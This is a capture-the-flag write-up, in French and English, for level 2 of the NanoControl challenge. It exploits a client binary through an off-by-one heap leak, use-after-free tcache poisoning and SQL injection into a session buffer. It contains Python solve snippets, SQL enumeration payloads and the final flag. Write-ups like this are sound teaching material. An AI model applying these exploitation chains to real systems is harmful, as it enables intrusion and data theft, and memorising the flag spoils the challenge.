# NanoControl - NanoControl (2/7)

## Solution (FR)

En utilisant les credentials obtenus au niveau 1, on peut se connecter à l'application NanoControl.

On arrive ensuite dans un menu qui permet de consulter, créer, modifier, renommer et supprimer des NanoBot hives.

Le challenge fournit le code source du client dans `application_client.c`, donc on peut commencer directement par lire les structures globales utilisées pour garder les hives en mémoire.

On a quelque chose qui ressemble à ça:

```c
typedef struct hive_s
{
    char *hive_name;
    size_t population;
} hive_t;

typedef struct app_data_s
{
    uint32_t hives_name_sizes[10];
    hive_t hives[10];
    char **session_id;
    char padding[128];
} app_data_t;
```

Le champ `session_id` est particulièrement intéressant, parce qu'il pointe vers la variable globale `current_session_id`.

```c
app_data_t app_data = {
    .hives_name_sizes = {0},
    .hives = {0},
    .session_id = &current_session_id,
};
```

L'application génère ce `current_session_id` au démarrage:

À première vue, ça semble seulement être un identifiant de session random. Par contre, il est utilisé plus tard quand on push les modifications vers le serveur.

La fonction fait essentiellement ceci:

```c
snprintf(
    cmd_buf,
    cmd_len,
    "INSERT INTO new_hive_requests (session_id) VALUES ('%s');",
    current_session_id
);
```

Donc si on peut contrôler `current_session_id`, on obtient une injection SQL.

Le problème est que `current_session_id` n'est pas directement éditable. Il faut trouver une primitive d'écriture.

On continue avec les fonctions du menu. `display_hive_info` a une validation d'index intéressante:

```c
if (errno != 0 || endptr == index_buf || index < 0 || index > MAX_HIVES)
{
    error("Invalid hive index.");
}

hive_t *hive = &app_data.hives[index];
UNBUFF_PRINTF("Hive '%s' has population %zu\n", hive->hive_name, hive->population);
```

Il y a un off-by-one: l'index `10` est accepté, même si les hives valides vont de `0` à `9`.

Comme `app_data.hives[10]` tombe directement sur `app_data.session_id`, le champ `hive_name` de cette fausse hive vaut `&current_session_id`. Quand le programme fait un `%s` dessus, il imprime les bytes du pointeur `current_session_id`.

Ça nous donne un leak de l'adresse heap du buffer de session.

Dans le solve, ça donne:

```python
rcvd = display_hive(10)
rcvd = rcvd.split(b"Hive '")[1].split(b"' has population")[0]
leak = int.from_bytes(rcvd, "little")
```

On a maintenant l'adresse de `current_session_id`. Il reste à écrire à cette adresse.

La suite du challenge se trouve dans les fonctions `create_hive`, `edit_hive`, `delete_hive` et `rename_hive`.

`create_hive` alloue un nom de hive et garde le pointeur dans `app_data.hives[index].hive_name`.

`edit_hive` alloue un nouveau nom, mais ne libère jamais l'ancien.

```c
app_data.hives_name_sizes[index] = (uint32_t)size;
hive->hive_name = new_name;
```

`delete_hive` libère le nom, mais ne remet pas le pointeur à `NULL` et ne vérifie pas si la hive est encore utilisée.

```c
free(app_data.hives[index].hive_name);
clearbit(&current_hive_array_state, index);
```

Finalement, `rename_hive` écrit directement dans le pointeur `hive->hive_name`.

Donc si une hive encore marquée comme utilisée pointe vers un chunk déjà libéré, `rename_hive` nous donne une écriture dans un chunk freed. On peut s'en servir pour empoisonner le tcache.

Le but est de faire retourner à `malloc(101)` l'adresse du buffer `current_session_id`.

Dans le solve, le heap feng shui ressemble à ça:

```python
create_hive(0, "A" * 64)
create_hive(1, "A" * 64)
edit_hive(0, "B" * 100)
edit_hive(1, "B" * 100)

create_hive(2, "A" * 64)
edit_hive(2, "B" * 100)

delete_hive(0)

edit_hive(1, "A" * 100)

delete_hive(2)
delete_hive(0)

rename_hive(1, p64(leak))

create_hive(2, "A" * 64)
edit_hive(2, "A" * 100)
edit_hive(2, "A" * 100)
rename_hive(2, "');<SQL> --")
```

L'idée est la suivante:

- on crée plusieurs chunks de la même taille que `current_session_id`;
- on fait en sorte que deux entrées de hive pointent vers le même chunk;
- on libère ce chunk tout en gardant une hive active qui pointe dessus;
- on utilise `rename_hive` pour écraser le pointeur `fd` du chunk dans le tcache avec l'adresse leakée de `current_session_id`;
- après deux allocations de la même taille avec `edit_hive`, `malloc` nous retourne un pointeur vers `current_session_id`;
- `rename_hive` écrit alors notre payload SQL directement dans le buffer de session.

Une fois qu'on contrôle `current_session_id`, `push_modifications` construit une requête comme ceci:

```sql
INSERT INTO new_hive_requests (session_id) VALUES ('');<SQL> --');
```

On peut donc injecter des requêtes SQL arbitraires.

Le serveur ne nous renvoie pas directement le résultat de n'importe quelle requête. Par contre, le menu contient une option qui affiche:

```sql
SELECT hive_name, population FROM hives;
```

Donc la stratégie est simple: on injecte des `INSERT INTO hives SELECT ...`, puis on utilise l'option "Get global NanoBot hives status" pour afficher le résultat.

Il faut juste faire attention à la longueur du payload, parce qu'on écrit dans un champ de taille limitée. Pour contourner ça, le solve crée des vues SQL avec des noms courts.

Premièrement, on crée une vue sur les tables disponibles:

```sql
CREATE VIEW a AS SELECT * FROM information_schema.tables
```

Ensuite, on affiche les noms de tables en les insérant dans `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),table_name,0 FROM a LIMIT 7
```

On repère une table au nom très subtil: `dddccciii`.

On crée ensuite une vue sur les colonnes de cette table:

```sql
CREATE VIEW b AS SELECT * FROM information_schema.columns WHERE table_name='dddccciii'
```

Puis on insère les noms de colonnes dans `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM b
```

On trouve la colonne `tayeule`. Il reste seulement à lire son contenu:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),tayeule,0 FROM dddccciii
```

On relance l'affichage du statut global, et le flag apparaît dans la liste des hives.

![flag](img/image.png)

## Solution (EN)

Using the credentials obtained in level 1, we can log into the NanoControl application.

We then reach a menu that lets us list, create, edit, rename and delete NanoBot hives.

The challenge gives us the client source code in `application_client.c`, so we can start directly by reading the global structures used to store local hives.

It looks roughly like this:

```c
typedef struct hive_s
{
    char *hive_name;
    size_t population;
} hive_t;

typedef struct app_data_s
{
    uint32_t hives_name_sizes[10];
    hive_t hives[10];
    char **session_id;
    char padding[128];
} app_data_t;
```

The `session_id` field is especially interesting because it points to the global `current_session_id` variable.

```c
app_data_t app_data = {
    .hives_name_sizes = {0},
    .hives = {0},
    .session_id = &current_session_id,
};
```

The application generates this `current_session_id` on startup:

At first glance, this only looks like a random session identifier. However, it is later used when pushing modifications to the server.

The function essentially does this:

```c
snprintf(
    cmd_buf,
    cmd_len,
    "INSERT INTO new_hive_requests (session_id) VALUES ('%s');",
    current_session_id
);
```

So if we can control `current_session_id`, we get SQL injection.

The problem is that `current_session_id` is not directly editable. We need to find a write primitive.

We continue with the menu functions. `display_hive_info` has an interesting index check:

```c
if (errno != 0 || endptr == index_buf || index < 0 || index > MAX_HIVES)
{
    error("Invalid hive index.");
}

hive_t *hive = &app_data.hives[index];
UNBUFF_PRINTF("Hive '%s' has population %zu\n", hive->hive_name, hive->population);
```

There is an off-by-one: index `10` is accepted, even though valid hives go from `0` to `9`.

Because `app_data.hives[10]` lands directly on `app_data.session_id`, the `hive_name` field of this fake hive is `&current_session_id`. When the program prints it with `%s`, it prints the bytes of the `current_session_id` pointer.

This gives us a heap leak for the session buffer.

In the solve script, this gives:

```python
rcvd = display_hive(10)
rcvd = rcvd.split(b"Hive '")[1].split(b"' has population")[0]
leak = int.from_bytes(rcvd, "little")
```

We now have the address of `current_session_id`. We still need to write to that address.

The rest of the challenge is in `create_hive`, `edit_hive`, `delete_hive`, and `rename_hive`.

`create_hive` allocates a hive name and stores the pointer in `app_data.hives[index].hive_name`.

`edit_hive` allocates a new name, but never frees the old one.

```c
app_data.hives_name_sizes[index] = (uint32_t)size;
hive->hive_name = new_name;
```

`delete_hive` frees the name, but does not reset the pointer to `NULL` and does not verify that the hive is currently used.

```c
free(app_data.hives[index].hive_name);
clearbit(&current_hive_array_state, index);
```

Finally, `rename_hive` writes directly into `hive->hive_name`.

So if an active hive points to a freed chunk, `rename_hive` gives us a write into freed memory. We can use that to poison the tcache.

The goal is to make `malloc(101)` return the address of the `current_session_id` buffer.

In the solve script, the heap grooming looks like this:

```python
create_hive(0, "A" * 64)
create_hive(1, "A" * 64)
edit_hive(0, "B" * 100)
edit_hive(1, "B" * 100)

create_hive(2, "A" * 64)
edit_hive(2, "B" * 100)

delete_hive(0)

edit_hive(1, "A" * 100)

delete_hive(2)
delete_hive(0)

rename_hive(1, p64(leak))

create_hive(2, "A" * 64)
edit_hive(2, "A" * 100)
edit_hive(2, "A" * 100)
rename_hive(2, "');<SQL> --")
```

The idea is:

- create multiple chunks of the same size as `current_session_id`;
- make two hive entries point to the same chunk;
- free that chunk while keeping an active hive pointing to it;
- use `rename_hive` to overwrite the freed chunk's tcache `fd` pointer with the leaked `current_session_id` address;
- after two same-size allocations with `edit_hive`, `malloc` returns a pointer to `current_session_id`;
- `rename_hive` then writes our SQL payload directly into the session buffer.

Once we control `current_session_id`, `push_modifications` builds a query like this:

```sql
INSERT INTO new_hive_requests (session_id) VALUES ('');<SQL> --');
```

We can now inject arbitrary SQL queries.

The server does not directly return the result of any query we run. However, the menu has an option that displays:

```sql
SELECT hive_name, population FROM hives;
```

So the strategy is simple: inject `INSERT INTO hives SELECT ...` queries, then use "Get global NanoBot hives status" to display the result.

We also have to keep the payload length in mind because we are writing through a limited-size field. To work around this, the solve script creates SQL views with short names.

First, we create a view over the available tables:

```sql
CREATE VIEW a AS SELECT * FROM information_schema.tables
```

Then we display table names by inserting them into `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),table_name,0 FROM a LIMIT 7
```

We find a very subtle table name: `dddccciii`.

We then create a view over the columns of that table:

```sql
CREATE VIEW b AS SELECT * FROM information_schema.columns WHERE table_name='dddccciii'
```

Then we insert the column names into `hives`:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),column_name,0 FROM b
```

We find the `tayeule` column. We only need to read its content:

```sql
INSERT INTO hives SELECT nextval('hives_id_seq'),tayeule,0 FROM dddccciii
```

We display the global status again, and the flag appears in the hive list.

![flag](img/image.png)

## Flag

`DCI{2-af2b88d6-f56c-49f4-a707-1daf49ca83a1}`
